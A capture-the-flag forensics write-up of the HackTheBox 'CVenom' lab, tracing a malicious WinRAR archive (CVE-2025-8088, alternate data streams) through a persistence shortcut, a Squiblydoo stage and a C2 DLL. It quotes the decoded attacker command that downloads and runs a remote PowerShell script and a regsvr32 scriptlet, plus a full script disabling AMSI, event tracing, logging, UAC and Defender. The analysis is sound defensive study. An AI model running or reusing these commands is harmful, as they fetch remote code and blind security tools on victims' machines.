> - Link write-up #1: https://hackmd.io/@bMGaKJbHSWqauGaKAUyYhA/H1k5dNYpge
> - Link write-up HTB #2.1: https://hackmd.io/@bMGaKJbHSWqauGaKAUyYhA/r1fD-H4FGe
> - Link write-up HTB #2.2: https://hackmd.io/@KanroRikaKemem/r1fD-H4FGe

### XIX. CVenom:
> - Link lab: https://app.hackthebox.com/sherlocks/CVenom
> - Đề bài:
> ![image](https://hackmd.io/_uploads/SyN6cohRMe.png)

#### 1. Identify the malicious file used as the initial infection vector. Provide its full path.
We have `CVs` folder in `Desktop` of `someone` user:
![image](https://hackmd.io/_uploads/Hy57iA60Ge.png)
Using Virus Total to check all of them, and they are clean. I also checked `History` database of Edge, but I didn't find anything here .-. But when checking for `Ayoub_Hedri.rar` on VirusTotal:
![image](https://hackmd.io/_uploads/ryyjdpWkml.png)
This `.rar` file is malicious.

**Answer:** `C:\Users\someone\Desktop\CVs\Ayoub_Hedri.rar`

#### 2. The attacker combined path traversal with a technique to hide a malicious file inside the initially delivered file's structure. What is this Windows file system feature called?
Check for this `.rar` file in `7z`:
![image](https://hackmd.io/_uploads/SyrpiTb1mg.png)
This path traversal accesses to `ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\EdgeUpdate.lnk`. I found this web about traversal path attack in WinRAR:
![image](https://hackmd.io/_uploads/rJw3ZAZy7l.png)
It is CVE-2025-8088. If WinRAR version is before 7.13, it will be suffered by this security vulnerablility.
![image](https://hackmd.io/_uploads/S1vGMCZJ7x.png)
According to [this web](https://viettelsecurity.com/vi/lo-hong-trong-winrar/), this vulnerabliity allows files that have special structure access to the system. It will write `.lnk` or `.exe`, then these file will be set off if we press some particular key compinations or, in this situation, it starts whenever the system reboots because of being written in `Startup` folder. Check this .`rar` file in [010 Editor](https://www.sweetscape.com/download/010editor/download_010editor_win64.html):
![image](https://hackmd.io/_uploads/rkJ7cCZJQe.png)
The technique used in this attack is NTFS streams service, in other words, it is Alternate Data Streams or ADS. The full name of a NTFS stream is of the form below.
```
<filename>:<stream name>:<stream type>
```
All files on an NTFS volume consist of at least one stream - the main stream. Users, however, can:
- Adding data to a file without changing its original view.
- Hiding data in a way that is "invisible" to the average user.

**Answer:** `Alternate Data Streams`

#### 3. What is the name and version of the vulnerable application that was used by the victim and facilitated the initial access entry point for the attacker?
Using Registry Explorer to check the version of `WinRAR.exe` in `SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall`:
![image](https://hackmd.io/_uploads/Hk0pPJMJQe.png)

**Answer:** `WinRAR 7.11`

#### 4. What is the CVE identifier for the vulnerability exploited?
According to the information founded in task 2, the answer is `CVE-2025-8088`.

**Answer:** `CVE-2025-8088`

#### 5. What is the full path, including the filename, of the malicious file dropped for persistence?
According to the information founded in task 2 and `$MFT`:
![image](https://hackmd.io/_uploads/S1fRKkzJQl.png)

**Answer:** `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\EdgeUpdate.lnk`

#### 6. What is the full path of the legitimate application whose component the malicious file was masquerading as?
In AmCache, I found these components:
![image](https://hackmd.io/_uploads/H1D48mmyQg.png)
I tried to fill the two answers but both of them are wrong:
![image](https://hackmd.io/_uploads/B1OBLXmy7x.png)
![image](https://hackmd.io/_uploads/ryut8X71Qg.png)
Recheck the content of question, I need to find an application, not its component. `MicrosoftEdgeUpdate.exe` is just the component of `msedge.exe`.
![image](https://hackmd.io/_uploads/Sy56UX7kQe.png)

**Answer:** `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`

#### 7. The malicious persistence file facilitates post-exploitation. What is the XOR key value used during the execution of a script that provides the attacker with remote execution while evading defenses on the endpoint?
Because `.lnk` was deleted, I will unrar the malicious `.rar` to find this `.lnk`:
![image](https://hackmd.io/_uploads/S10yhQm17e.png)
We have `fix.py` here:
``` py
import struct
import zlib

src = r"C:\Users\Ha Nguyen\Desktop\CTF\CVenom\Work\Ayoub_Hedri.rar"
dst = r"C:\Users\Ha Nguyen\Desktop\CTF\CVenom\Work\stm_fixed.rar"

data = bytearray(open(src, "rb").read())
crc_off = 0x77D
body_off = 0x781
body_len = 2 + 157
type_off = 0x783
orig = struct.unpack("<I", data[crc_off:crc_off + 4])[0]
calc = zlib.crc32(bytes(data[body_off:body_off + body_len])) & 0xFFFFFFFF
print(hex(orig), hex(calc))
assert orig == calc
assert data[type_off] == 3
data[type_off] = 2
new_crc = zlib.crc32(bytes(data[body_off:body_off + body_len])) & 0xFFFFFFFF
data[crc_off:crc_off + 4] = struct.pack("<I", new_crc)
open(dst, "wb").write(data)
print(hex(new_crc))
```
![image](https://hackmd.io/_uploads/rJJrhmQJQe.png)
The above script edits the copy version of `Ayoub_Hedri.rar` so that `7z.exe` can read the ADS payload. Because `Block[2]` is a service header (`HeadType = 3`), this block are not show in 7z so that we only see `.pdf` file. This script changes `HeadType` to `2` (normal file header), then 7z can treat this block like a normal file, and we can extract this block. Check for its information:
![image](https://hackmd.io/_uploads/SkjwnQ717e.png)
Then extract it:
![image](https://hackmd.io/_uploads/SyD337XkXx.png)
![image](https://hackmd.io/_uploads/rkvNRmX17g.png)
Using DIE to check this `.bin` file:
![image](https://hackmd.io/_uploads/HJ96UEmkme.png)
It's our `.lnk` that we're finding. Using `LECmd.exe` to analyse this file:
![image](https://hackmd.io/_uploads/HJPg_NQyQx.png)
The above script accesses `PowerShell.exe`, then uses base64 combined with the key is `$k=90` (`0x5A` in hex).

**Answer:** `0x5A`

#### 8. What is the full remote URL of the script executed to bypass and disable defenses?
Using the following script to decode the payload:
``` py
import base64
e = "Ex8CchMIF3p9Mi4uKilgdXUoOy10PTMuMi84Lyk/KDk1NC4/NC50OTU3dSk0andqLSMjdR0/LikvPTsOPzQpMjV1NzszNHUpOyM1NDsoO3QqKWt9c2EJLjsoLncJNj8/Knp3KXpvYSg/PSksKGloenUpenU0enUvenUzYDIuLipgdXVrbWhrb2JrbGhtdS8qPjsuP3QpOS56KTkoNTgwdD42Ng=="
print("".join(chr(b ^ 90) for b in base64.b64decode(e)))
```
We get this result:
``` powershell
IEX(IRM 'https://raw.githubusercontent.com/sn0-0wyy/GetsugaTensho/main/sayonara.ps1');Start-Sleep -s 5;regsvr32 /s /n /u /i:http://1721581627/update.sct scrobj.dll
```
The above script downloads `sayonara.ps1`, 5s after that, [Squiblydoo](https://socprime.com/blog/squiblydoo-attack-analysis-detection-and-mitigation/) technique is used to downloads `http://1721581627/update.sct` by using `regsvr32.exe` and executes the downloaded file, with the support of `scrobj.dll`.
![image](https://hackmd.io/_uploads/S1_g-fPyXx.png)

**Answer:** `https://raw.githubusercontent.com/sn0-0wyy/GetsugaTensho/main/sayonara.ps1`

#### 9. When did the defense evasion script ran to suppress security features on the endpoint?
We have the following information:
![image](https://hackmd.io/_uploads/HyMnZGDyme.png)
In `winevt\Logs\Microsoft-Windows-PowerShell%4Operational.evtx`, I found this script:
![image](https://hackmd.io/_uploads/Sy0NSMvkXe.png)
Its readable version:
``` powershell
Set-PSReadLineOption -HistorySaveStyle SaveNothing
$1q2uzx = [Ref]
$amsiUtils = $1q2uzx.Assembly.GetType("System.Management.Automation.AmsiUtils")
$amsiInitFailed = $amsiUtils.GetField("amsiInitFailed", "NonPublic,Static")
$amsiInitFailed.SetValue($null, $true)
$systemCore = [Reflection.Assembly]::LoadWithPartialName("System.Core")
$eventProviderType = $systemCore.GetType("System.Diagnostics.Eventing.EventProvider")
$mEnabledField = $eventProviderType.GetField("m_enabled", "NonPublic,Instance")
$psEtwLogProviderType = [Ref].Assembly.GetType("System.Management.Automation.Tracing.PSEtwLogProvider")
$etwProviderField = $psEtwLogProviderType.GetField("etwProvider", "NonPublic,Static")
$etwProviderInstance = $etwProviderField.GetValue($null)
$mEnabledField.SetValue($etwProviderInstance, 0)
New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Force
New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" -Force
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -Value 0 -Force
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" -Name "EnableModuleLogging" -Value 0 -Force
$null = reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v EnableLUA /t REG_DWORD /d 0 /f 2>$null
Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableBlockAtFirstSeen $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableEmailScanning $true -ErrorAction SilentlyContinue
Set-MpPreference -DisableScriptScanning $true -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath $env:TEMP -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath "$env:USERPROFILE\AppData\LocalLow\Microsoft\CryptnetUrlCache" -ErrorAction SilentlyContinue
```
It deletes commands in `ConsoleHost_history.txt`, disables AMSI (Antimalware Scan Interface), ETW (Event Tracing for Windows), UAC (User Account Control) and Windows Defender, and enable logging function of Script Block and Module. Check the Details tab of this event to find the execute timestamp:
![image](https://hackmd.io/_uploads/H1SsdfPJXe.png)

**Answer:** `2026-08-14 10:19:11`

#### 10. The script execution downloads an unconventional file to facilitate remote execution for the attacker. What is the remote IP address from where it is downloaded?
We have this URL: `http://1721581627/update.sct`. Convert `1721581627` from dec to IP:
![image](https://hackmd.io/_uploads/SkRQKzwyXe.png)

**Answer:** `102.157.64.59`

#### 11. What is the name of the technique the attacker used in the previous question?
According to task 8, this attack technique is `Squiblydoo`.

**Answer:** `Squiblydoo`

#### 12. During the final stage of the attack, the unconventional file drops a PE payload onto the system to establish remote shell access. What is the full remote URL from where the payload was fetched?
In the script in task 9, there is a exclusive path:
![image](https://hackmd.io/_uploads/H12PRGDy7x.png)
![image](https://hackmd.io/_uploads/rkr5CMwyQx.png)
`CryptnetUrlCache` folder is a part of the Internet Cache, it is created when visiting a website, then the next time visiting that website, the resources in that folder are loaded in the browser, and only the changes to the web page since the last visiting of the page are downloaded from the Internet, that makes it seem like the web page is loading faster. The contents of the folder are created by the Cryptographic Services. These are accessed by the Cryptography API. Using [`cryptnet-dump`](https://github.com/truekonrads/ocspcryptneturlcache) to analyse this folder:
![image](https://hackmd.io/_uploads/S1ADDu_kQx.png)
![image](https://hackmd.io/_uploads/BkCnD__1Xg.png)
In the above table, there is an URL containing `102.157.64.59`. Display its full path:
![image](https://hackmd.io/_uploads/HyQPY_dkQg.png)
Its data is in `C\\Users\\someone\\AppData\\LocalLow\\Microsoft\\CryptnetUrlCache\\Content\\71344B6AF035A29EF8737533CE450492`.

**Answer:** `http://102.157.64.59/msgedgeupdate.dll`

#### 13. What is the SHA-256 hash of the C2 payload?
Check the SHA256 hash of `CryptnetUrlCache\\Content\\71344B6AF035A29EF8737533CE450492`:
![image](https://hackmd.io/_uploads/SyRN9dOJXg.png)

**Answer:** `df881a2b494660ed5051806eab733ab564e3ec26c3cf42272d728bf1906d8c19`

#### 14. During the final stage, the C2 payload decrypts obfuscated shellcode. What is the XOR key used in the shellcode decryption?
Check for the program language of this `.dll` file by using DIE:
![image](https://hackmd.io/_uploads/S12XyFdymx.png)
Using [`upx`](https://github.com/upx/upx) to remove packaging layers, then using IDA to analyse the new file:
![image](https://hackmd.io/_uploads/By1isKd1ml.png)
In `Start` function, beside `xor reg reg`, I found this instrution:
![image](https://hackmd.io/_uploads/S1yy0KuJ7l.png)
![image](https://hackmd.io/_uploads/SJ08At_y7g.png)
- `VirtualAlloc(0, 0x200, 0x3000, 0x40)` allocates 512 bytes for `PAGE_EXECUTE_READWRITE` (`0x3000 = MEM_COMMIT | MEM_RESERVE, 0x40 = RWX`).
- The first lap copies 128 DWORDs (128×4 = 512 bytes) from `unk_1F9FA4000` (encoded blob in `.dll`) to the allocated region.
- The second lap decodes each of DWORDs: `v0[i] = bswap32( ROR32(v0[i], 13) ^ 0xDEAD1899 )`. For each DWORD: Rotate right 13 bits $\rightarrow$ XOR with `0xDEAD1899` $\rightarrow$ Reverse byte order.
- `VirtualFree(v0, 0, 0x8000) (MEM_RELEASE)` is used to release memory region.

**Answer:** `0xDEAD1899`

#### 15. What is the full C2 address from where the attacker maintains their remote access?
In `Start()` function, go to `unk_1F9FA4000` in Hex View-1:
![image](https://hackmd.io/_uploads/SJxUp0YkXg.png)
Export 512 bytes of this memory region by using Shift + E, then save as `blob.bin`:
![image](https://hackmd.io/_uploads/BkPICAYymg.png)
![image](https://hackmd.io/_uploads/SJYd2AFkXl.png)
![image](https://hackmd.io/_uploads/SJqORCYkQg.png)
Using the following script to get the before-XOR-data `shellcode.bin`:
``` py
import struct
import sys

KEY = 0xDEAD1899
M = 0xFFFFFFFF
def ror(x, n): return ((x >> n) | (x << (32 - n))) & M
def bswap(x): return struct.unpack("<I", struct.pack(">I", x))[0]
def decrypt(data):
    out = bytearray()
    for i in range(0, len(data), 4):
        d = struct.unpack("<I", data[i:i + 4])[0]
        out += struct.pack("<I", bswap(ror(d, 13) ^ KEY))
    return bytes(out)
raw = open(sys.argv[1], "rb").read()[:512]
open(sys.argv[2], "wb").write(decrypt(raw))
```
![image](https://hackmd.io/_uploads/HJRTZkcJ7g.png)
Using IDA to analyse `shellcode.bin`:
![image](https://hackmd.io/_uploads/H1oSe-jJQx.png)
`v11 = 0x3B409D66C4760002LL;` is `sockaddr_in` structure, it contains the information of C2 Server. Little-Endian is used to save this variable, so the byte order is `02 00 | 76 C4 | 66 9D 40 3B`:
- `02 00`: `AF_INET`
- `76 C4`: Port `0x76C4 = 30404`
- `66 9D 40 3B`: `102.157.64.59`

**Answer:** `102.157.64.59:30404`

#### 16. After establishing a C2 connection, the payload is deleted as part of the attack's cleanup. How long (in seconds) was the C2 payload active before it was deleted?
In `$MFT`, I found a deleted `msedgeupdate.dll` file in `C:\Users\someone\AppData\Local\Temp`:
![image](https://hackmd.io/_uploads/ryCcvbiJQx.png)
Its creating timestamp is `2026-08-14 15:19:23`. Now I will analyse `$J` file:
> `$J` is a part of `$USNJrnl` metadata file. `$J` stores the information of files-changing (modify, remove,...). We can combine `$MFT` and `$J` to have the more detail artifacts.

![image](https://hackmd.io/_uploads/Bkl3YbjkXx.png)
Using `TimelineExplorer.exe` to find the timestamp:
![image](https://hackmd.io/_uploads/B1-5pbj1ml.png)
The file was deleted at `15:28:20`, or 537s after file-creating.

**Answer:** `537`
